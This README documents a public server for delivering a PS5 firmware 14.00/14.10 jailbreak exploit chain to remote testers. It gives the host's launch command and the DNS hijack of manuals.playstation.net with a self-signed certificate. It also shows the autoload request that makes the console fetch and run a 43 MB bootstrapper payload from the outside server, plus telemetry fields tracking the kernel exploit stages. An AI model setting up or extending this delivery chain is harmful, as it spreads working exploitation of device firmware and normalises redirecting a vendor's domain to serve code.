# PS5 14.00–14.10 — Kraken Tester Server

One folder, one command, one public server for remote testers on PS5 **14.00** and **14.10**.
No PC software for testers, no YouTube, no inbound TCP 9021 port-forward.
The server runs Inkjet automatically for testers (Jailbreak → Load HEN).

```
Tester/
├── server.py     one command: DNS + HTTPS exploit page + HTTP bootstrapper
├── README.md     this file (host + tester steps, telemetry, capacity)
└── logs/         created on first run: events.log + telemetry.jsonl
```

## 1. Start the server (host)

From the repository root:

```sh
sudo python3 Tester/server.py --ip <PUBLIC_IP>
```

That starts:

| Service | Port | Purpose |
|---|---|---|
| DNS | **UDP 53** | `manuals.playstation.net` → `<PUBLIC_IP>` |
| HTTPS | **TCP 443** | serves the existing exploit page and receives beacons |
| HTTP | **TCP 80** | serves `/hen/bootstrapper.elf` for the console to pull |

Open **UDP 53**, **TCP 443**, and **TCP 80** on the host firewall / cloud
security group. A small VPS with a static public IPv4 is ideal; a laptop works
if its router forwards those ports to it. `--https-port`, `--http-port`,
`--dns-port`, and `--bind` exist for local testing.

The TLS certificate is self-signed for `manuals.playstation.net`; testers accept
the certificate prompt once. `--cert PATH` overrides it.

How HEN loads without the server reaching the console:
- `Tester/server.py` injects `window.HEN_AUTOLOAD_URL` into `index.html`.
- After a successful probe (`probe757` on 14.00, or `probe1410` auto-selected on
  14.10), the page sends an HTTP GET to the console's local `socksrv` on TCP 9021:
  `http://127.0.0.1:9021/?uri=http://<PUBLIC_IP>/hen/bootstrapper.elf`
- `socksrv` downloads the source-rebuilt `bootstrapper.elf` from the public
  server and spawns the full AniketosHEN stack (util → daemon → Toolbox).
- Only the PS5's **outbound** DNS/HTTPS/HTTP are needed — no NAT traversal.

## 2. Give testers these steps

1. **Settings → Network → Settings → Set Up Internet Connection**
2. Select your network → **Options** → **Advanced Settings**
3. **DNS Settings → Manual**
   - **Primary DNS:** the server IP printed by the host
   - **Secondary DNS:** blank (or `0.0.0.0`)
4. Save and open **User's Guide**.
5. Accept the certificate prompt once, then keep the page open for 20–60 s
   while Inkjet runs **Jailbreak** and **Load HEN** automatically.
6. HEN appears on Home (stats overlay / Toolbox). **The first Jailbreak can
   miss (`leak=none` tail miss) — retries are normal and expected.** Close and
   reopen User's Guide and try again; it can take several attempts.
7. Restore DNS to Automatic afterwards if desired.

> **kstuff-ng note:** the Tester server currently auto-sends only the
> AniketosHEN bootstrapper. The optional experimental kstuff-ng no-TF payload
> under `artifacts/kstuff/` is not auto-loaded by the Tester flow yet; see the
> main README and `artifacts/kstuff/README.md` for its status/caveats.

Tester prompt example:

> PS5 14.00 test: set your PS5 DNS to **`<SERVER_IP>`** (Manual, secondary
> blank), open **User's Guide**, accept the cert prompt, keep the page open
> ~30 s. If HEN doesn't appear, close and reopen User's Guide. That's it!

## 3. What the server records (useful data, not a log dump)

The server prints concise one-line events and writes:

- `Tester/logs/events.log` — readable, one line per meaningful event
- `Tester/logs/telemetry.jsonl` — same events as JSON for analysis
- `https://<PUBLIC_IP>/tester/stats` — live counters as JSON
- terminal summary on Ctrl-C

Tracked events:

| Event | What it tells you |
|---|---|
| `page_load` | tester reached the exploit page (includes User-Agent) |
| `attempt_start` | `probe757`/`probe1410` started (pid) |
| `attempt_setup` | tail reclaim hit or missed (`tail_hit=1/0`) |
| `attempt_candidate` | table/fake-fd stage (`ready`, `hit`) |
| `attempt_cred` | 14.10 credential walk (`credOk`) |
| `probe_entry` | `elfldr` entry result (`ok`, `out`, `CODEEXEC`) |
| `probe_result` | `success`, `tail_miss`, `candidate_miss`, or `other_fail` |
| `verdict` | final verdict and attempt duration |
| `userland_fail` | failure before the kernel probe (`WEAKPTR_SHAPE_FIRST`, stage stops) |
| `stage_weak` | preload/geometry diagnostic from `arw.js` when weakptr shape fails |
| `bootstrapper_http` | console downloaded `bootstrapper.elf` (bytes) |
| `hen_pull` | page reports socksrv response and whether logs showed `boot step: done` / `welcome to AniketosHEN` |

Primary counters: attempts, successes, **tail misses**, **candidate misses**,
**userland failures**, bootstrapper pulls, HEN confirmations, unique testers.

Useful derived metrics after a test round:
- success rate per attempt = successes / attempts
- tail-miss share = tail_misses / attempts
- candidate-miss share = candidate_misses / attempts
- HEN completion = hen_confirmed / successes

## 4. How many testers can this support?

Each **miss** downloads only the page assets (~0.7 MB).
Each **successful HEN load** additionally downloads the 43.4 MB
`bootstrapper.elf` (AniketosHEN 2.1 port), so budget **~44 MB per successful test**.

| Server uplink | Concurrent HEN pulls (each finishes in ~) | Comfortable concurrent testers |
|---:|---:|---:|
| 100 Mbps | 10 in ~40 s, 20 in ~75 s | ~10–20 |
| 500 Mbps | 25 in ~20 s, 50 in ~40 s | ~30–50 |
| 1 Gbps | 50 in ~20 s, 100 in ~40 s | ~50–100 |

- DNS and HTTPS page traffic are tiny; **the 43.4 MB bootstrapper download is
  the bottleneck**.
- 100–200 sequential testers are trivial at any of these speeds.
- Recommended VPS for a public test round: **1–2 vCPU, 1–2 GB RAM, 1 Gbps**
  uplink. 100 Mbps works for small batches.
- 100 successful tests ≈ **4.7 GB** of traffic. Misses are almost free.
- If you need hundreds of simultaneous testers later, offload
  `/hen/bootstrapper.elf` to object storage/CDN or compress the payload.

## 5. Local smoke test without root

```sh
python3 Tester/server.py --ip 127.0.0.1 --bind 127.0.0.1 \
  --dns-port 15353 --https-port 8443 --http-port 8080 \
  --upstream-dns ''
```

Then open `https://127.0.0.1:8443/document/en/ps5/index.html` (accept cert) and
`http://127.0.0.1:8080/hen/bootstrapper.elf`.

## Files touched outside Tester/

- `document/en/ps5/src/poc/payload.probe757.js` — optional `HEN_AUTOLOAD_URL`
  handoff (only runs when the Tester server injects the variable).
- `artifacts/aniketoshen-1400/bootstrapper.elf` — served bootstrapper.
